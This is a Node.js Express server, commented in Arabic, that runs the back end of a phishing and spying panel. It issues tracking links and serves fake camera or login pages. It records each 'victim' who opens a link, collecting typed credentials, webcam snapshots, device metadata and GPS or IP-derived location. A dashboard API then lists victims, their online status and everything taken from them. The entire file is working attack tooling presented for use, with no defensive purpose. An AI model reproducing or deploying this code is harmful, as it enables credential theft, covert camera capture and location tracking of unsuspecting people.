const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '25mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const DIR = path.join(__dirname, 'captures');
if (!fs.existsSync(DIR)) fs.mkdirSync(DIR);

const victims = new Map();
const ONLINE_WINDOW = 30 * 1000; // 30 ثانية

function isOnline(v) {
  return v.lastSeen > 0 && (Date.now() - v.lastSeen) < ONLINE_WINDOW;
}

// توليد رابط — بدون إنشاء ضحية
app.get('/newlink', (req, res) => {
  const type = req.query.type || 'camera';
  const id = crypto.randomBytes(4).toString('hex');
  res.json({
    id,
    url: `https://${req.get('host')}/p/${id}?type=${type}`
  });
});

// فتح الرابط — هنا تُسجل الضحية فعلياً
app.get('/p/:id', (req, res) => {
  const id = req.params.id;
  const type = req.query.type || 'camera';
  let v = victims.get(id);

  if (!v) {
    v = {
      id,
      type,
      created: Date.now(),
      lastSeen: Date.now(),
      opened: true,
      creds: [],
      frames: [],
      meta: [],
      location: null
    };
    victims.set(id, v);
    console.log('[NEW]', id, type);
  } else {
    v.lastSeen = Date.now();
    v.opened = true;
  }

  const page = v.type === 'camera' ? 'cm.html' : 'login.html';
  res.sendFile(path.join(__dirname, 'public', page));
});

// ping — يبقي الضحية متصل
app.post('/api/ping/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.lastSeen = Date.now();
  v.opened = true;
  res.json({ ok: true });
});

// creds
app.post('/api/creds/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.creds.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// frames
app.post('/api/frame/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.image || '').replace(/^data:image\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const facing = req.body.facing || 'front';
  const name = `${req.params.id}_${facing}_${Date.now()}.jpg`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.frames.push({ file: name, facing, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// meta
app.post('/api/meta/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.meta.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// loc
app.post('/api/loc/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.location = {
    lat: req.body.lat,
    lon: req.body.lon,
    acc: req.body.acc,
    alt: req.body.alt || null,
    heading: req.body.heading || null,
    speed: req.body.speed || null,
    source: req.body.source || 'gps',
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// IP fallback
app.get('/api/ip-loc/:id', async (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  try {
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    if (!ip || ip === '::1' || ip === '127.0.0.1') return res.json({ error: 'local_ip' });
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,regionName,city,lat,lon,timezone,isp,query`);
    const data = await r.json();
    if (data.status === 'success' && !v.location) {
      v.location = {
        lat: data.lat, lon: data.lon, acc: 50000,
        source: 'ip',
        country: data.country, region: data.regionName, city: data.city,
        isp: data.isp, ip: data.query, ts: Date.now()
      };
    }
    res.json({ ok: true });
  } catch (e) {
    res.json({ error: e.message });
  }
});

// كل الضحايا
app.get('/api/victims', (req, res) => {
  res.json([...victims.values()]
    .filter(v => v.opened)
    .map(v => ({
      id: v.id,
      type: v.type || 'camera',
      created: v.created,
      credsCount: v.creds.length,
      framesCount: v.frames.length,
      lastCred: v.creds[v.creds.length - 1] || null,
      lastFrame: v.frames[v.frames.length - 1]?.file || null,
      hasLocation: !!v.location,
      online: isOnline(v),
      lastSeen: v.lastSeen
    })));
});

// ضحية واحدة
app.get('/api/victim/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  res.json({
    id: v.id,
    type: v.type,
    created: v.created,
    creds: v.creds,
    meta: v.meta,
    location: v.location,
    frames: v.frames,
    online: isOnline(v),
    lastSeen: v.lastSeen
  });
});

// frame
app.get('/frame/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// حذف ضحية
app.delete('/api/victim/:id', (req, res) => {
  const id = req.params.id;
  const v = victims.get(id);
  if (!v) return res.status(404).end();
  if (v.frames) {
    v.frames.forEach(f => {
      const fp = path.join(DIR, f.file);
      try { if (fs.existsSync(fp)) fs.unlinkSync(fp); } catch(e) {}
    });
  }
  victims.delete(id);
  console.log('[DELETE]', id);
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  const opened = [...victims.values()].filter(v => v.opened);
  const online = opened.filter(v => isOnline(v)).length;
  res.send(`<h1>Panel Server Running</h1><p>Victims: ${opened.length} | Online: ${online}</p>`);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => console.log(`[+] server on ${PORT}`));ㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤ
